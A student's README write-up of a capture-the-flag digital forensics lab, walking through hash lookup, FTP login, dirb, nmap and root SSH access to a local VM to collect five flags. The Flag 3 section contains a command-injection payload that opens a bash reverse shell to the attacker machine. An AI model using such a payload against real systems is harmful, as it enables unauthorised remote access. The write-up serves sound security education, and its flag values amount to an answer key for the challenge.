# Digital Forensics

## Overview

This repository documents the investigation process for a **Digital Forensics challenge**. The objective was to analyze a vulnerable virtual machine and recover hidden evidence (flags) through forensic analysis and system enumeration.

The investigation follows a structured approach including **hash analysis, FTP enumeration, directory discovery, network scanning, and privilege escalation**.

---

# Lab Environment

**Tools Used**

* Kali Linux
* Oracle VirtualBox
* Nmap
* Dirb
* FTP Client
* Linux command line tools

**Target Machine**

* Vulnerable forensic VM
* Target IP: `192.168.56.102`

The VM was imported into VirtualBox and connected using a **Host-only network adapter** to allow communication with the Kali Linux machine. 

<img width="622" height="383" alt="image" src="https://github.com/user-attachments/assets/c03337bf-54ec-4d69-b46d-a365ebaa0b39" />


---

# Investigation Steps

## Flag 1 - Hash Analysis

The challenge provided two cryptographic hashes:

```
MD5:  b6d767d2f8ed5d21a44b0e5886680cb9
SHA1: 12c6fc06c99a462375eeb3f43dfd832b08ca9e17
```

Using a reverse hash lookup tool **"https://hashes.com/en/decrypt/hash"**, both hashes were resolved to:

```
22
```

This value represents **Flag 1**.

---

## Flag 2 - FTP Enumeration

An FTP server was available on the target system.

<img width="923" height="229" alt="image" src="https://github.com/user-attachments/assets/1ee7f85a-066f-4d1f-8487-ad63e49c25d3" />


Login credentials discovered:

```
Username: test
Password: test
```

Steps performed:

1. Connect to FTP server
2. List directories
3. Download `hint.txt`
<img width="880" height="434" alt="image" src="https://github.com/user-attachments/assets/8281d9bc-c285-4a8d-8b0e-f685026fcef2" />

With the hint given, 
<img width="917" height="376" alt="image" src="https://github.com/user-attachments/assets/2652f71d-594f-4ec4-95b9-c8fadde69215" />

4. Search the `files` directory

<img width="881" height="467" alt="image" src="https://github.com/user-attachments/assets/e49abbdd-2184-4843-a185-021286f510ea" />


Inside the directory, the file `FLAG2.txt` was found.

<img width="424" height="185" alt="image" src="https://github.com/user-attachments/assets/9d5c8e93-c3b4-4b0c-a575-df7823db797e" />


```
Flag 2 = 44
```

---

## Flag 3 - Web Directory Enumeration

<img width="923" height="123" alt="image" src="https://github.com/user-attachments/assets/7603869e-25dd-4191-9c62-12a7df51f712" />


To discover hidden directories on the web server, directory brute forcing was performed using:

```
dirb http://192.168.56.102
```

Several directories were discovered including:

<img width="758" height="598" alt="image" src="https://github.com/user-attachments/assets/b86a5b83-c546-45b4-90d9-6c87406142ed" />

```
/admin
/backdoor
/data
/database
/hide
/php
```

Further enumeration revealed a vulnerable PHP script allowing command execution.

```
ping 127.0.0.1; bash -c “bash -i >& /dev/tcp/192.168.56.103/2222 0>&1”
```

<img width="839" height="333" alt="image" src="https://github.com/user-attachments/assets/4f8a5eec-2fe2-410d-9c21-5ba0e9fea570" />

<img width="958" height="442" alt="image" src="https://github.com/user-attachments/assets/d2a0c51f-872d-4162-93b7-f915a71bf221" />


After exploring the directories, the file was found:

```
/php/readme/FLAG/FLAG3.txt
```

```
Flag 3 = 66
```

---

## Flag 4 - Network Port Scanning

<img width="963" height="137" alt="image" src="https://github.com/user-attachments/assets/b46a372b-ff54-4a5e-8cb6-a41b7566c9bb" />

A full port scan was conducted using Nmap:


```
nmap -sC -sV -p- 192.168.56.102
```
<img width="858" height="469" alt="image" src="https://github.com/user-attachments/assets/c8c4245a-374d-40bf-9dbe-31199ffcb38f" />

A hidden HTTP service was discovered:

<img width="959" height="507" alt="image" src="https://github.com/user-attachments/assets/cf17fe62-19bb-4a83-ad68-5a2260aea4ce" />

```
Port: 14545
```

Browsing the service:

```
http://192.168.56.102:14545
```
<img width="965" height="657" alt="image" src="https://github.com/user-attachments/assets/0447374a-5acf-4bf4-959f-6d627f16a5af" />

Inspecting the **page source code** revealed the next flag.

<img width="870" height="551" alt="image" src="https://github.com/user-attachments/assets/8ed465d9-8a50-4155-a8ee-d4a8d46e1277" />


```
Flag 4 = 88
```

---

## Flag 5 - Root Access

<img width="951" height="126" alt="image" src="https://github.com/user-attachments/assets/70f7f77c-71ec-4048-b72a-cac4db8732fc" />

The hint suggested combining previous flags to form the root password.

```
Flags: 22 44 66 88
Password guess: 22446688
```

Using SSH:

```
ssh root@192.168.56.102
```
<img width="950" height="531" alt="image" src="https://github.com/user-attachments/assets/5012db57-7f9c-43f6-8096-33d809bef69a" />

After gaining root access, a file named `hint.txt` pointed to a **subfolder directory**.

Inside the directory:

<img width="978" height="541" alt="image" src="https://github.com/user-attachments/assets/0952c82f-2f3d-4251-94f5-72ed9f7e33f0" />

```
subfolder/FLAG
```

```
Flag 5 = 99
```

---

# Final Result

```
Flag1 = 22
Flag2 = 44
Flag3 = 66
Flag4 = 88
Flag5 = 99
```
---

# Skills Demonstrated

* Digital forensic investigation workflow
* Hash verification and analysis
* FTP service enumeration
* Web directory brute forcing
* Network reconnaissance with Nmap
* Command execution exploitation
* Privilege escalation and system access

---

# Disclaimer

This project was conducted in a **controlled lab environment for educational purposes only**.

---

# Author

Hsu Shun Lae

---
